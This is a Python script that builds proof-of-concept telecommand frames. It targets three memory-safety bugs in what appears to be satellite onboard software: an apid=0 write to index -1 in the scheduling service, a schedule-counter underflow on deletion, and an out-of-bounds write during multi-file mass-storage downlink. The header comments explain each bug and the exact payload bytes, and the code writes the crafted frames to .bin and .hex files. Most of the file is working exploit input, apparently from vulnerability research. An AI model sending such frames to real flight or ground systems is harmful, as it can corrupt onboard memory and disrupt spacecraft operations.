#!/usr/bin/env python
# encoding: utf-8
# ------------------------------------------------------------------
# @FileName     : build_poc_batch3.py
# @Author       : zqy
# @Version:     : python3.13
# @Time         : 2026/12/23
# @Software     : VSCode
# @Description  : 批量 PoC 生成器第三组——N6 写侧/N7 计数器/候选1 聚合越界
# @Details      :
#   【N6】enable_disable_schedule_apid_release（原始 :365/:367）apid=0 时
#     写 schs_apids_enabled[-1]＝结构体前一成员 sch_arr_full（语义顶替）。
#     ST[11]/1 payload 4B data[3]=0；门只有 subtype∈{1,2} 与 apid<8（0 放行）。
#   【N7】scheduling_remove_schedule_api（原始 :456-460）按 app_id+seq_count
#     匹配任意槽（不查 pos_taken），空池全零槽即命中 (0,0)→nmbr_of_ld_sched--
#     从 0 回绕。ST[11]/5 payload 3B data[1]=apid=0、data[2]=seqc=0，两帧。
#   【候选1】mass_storage_downlink_api 多文件聚合写（原始 :873/:890）：
#     EXT_WOD_LOG 连传两个 2047B 文件后 DOWNLINK num=2——第二文件写
#     data[2052..4098) 越过 data_ext[4][2051] 行 0 进入行 1（池内相邻槽）。
#     3 帧：uplink(sid=10,2047B)×2＋downlink(sid=10,num=2)。
#   【用法】python -B build_poc_batch3.py   # 生成 3 组 .bin/.hex
# ------------------------------------------------------------------
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from build_poc import build_frame, xor  # noqa: E402

NODE = 1
DEST_ID = 6
SCHS_SID = 13
EXT_WOD_SID = 10
SER_MS = 15
SUB_MS_UPLINK = 14
SUB_MS_DOWNLINK = 9
SER_SCHS = 11
SUB_ENABLE = 1
SUB_DELETE = 5


def main():
    out_dir = Path(__file__).resolve().parent

    # N6：ST[11]/1 payload 4B，data[3]=apid=0
    f = build_frame(bytes([0, 0, 0, 0]), SER_SCHS, SUB_ENABLE)
    (out_dir / "n6_enable_apid0.bin").write_bytes(f)
    (out_dir / "n6_enable_apid0.hex").write_text(f.hex() + "\n",
                                                 encoding="ascii")
    print(f"[n6] 帧={len(f)}B（apid=0 → 写 schs_apids_enabled[-1]）")

    # N7：ST[11]/5 payload 3B（apid=0, seqc=0）×2
    frames = build_frame(bytes([0, 0, 0]), SER_SCHS, SUB_DELETE) * 2
    (out_dir / "n7_counter_underflow.bin").write_bytes(frames)
    print(f"[n7] 2 帧（空池 (0,0) 命中 → 计数器 0-1-2 回绕）")

    # 候选1：EXT_WOD 两文件 ~2047B ＋ DOWNLINK num=2
    content_a = bytes(range(256)) * 8          # 2048→截 2047：特征 A
    content_a = content_a[:2047]
    content_b = bytes([0xB0 + (i % 16) for i in range(2047)])  # 特征 B
    f1 = build_frame(bytes([EXT_WOD_SID, 0, 0]) + content_a,
                     SER_MS, SUB_MS_UPLINK)
    f2 = build_frame(bytes([EXT_WOD_SID, 0, 0]) + content_b,
                     SER_MS, SUB_MS_UPLINK)
    f3 = build_frame(bytes([EXT_WOD_SID, 0, 1, 2]), SER_MS, SUB_MS_DOWNLINK)
    blob = f1 + f2 + f3
    (out_dir / "cand1_downlink_agg.bin").write_bytes(blob)
    (out_dir / "cand1_downlink_agg.hex").write_text(
        "\n".join(f.hex() for f in (f1, f2, f3)) + "\n", encoding="ascii")
    print(f"[cand1] 帧1={len(f1)}B 帧2={len(f2)}B 帧3={len(f3)}B 总={len(blob)}B")


if __name__ == "__main__":
    main()
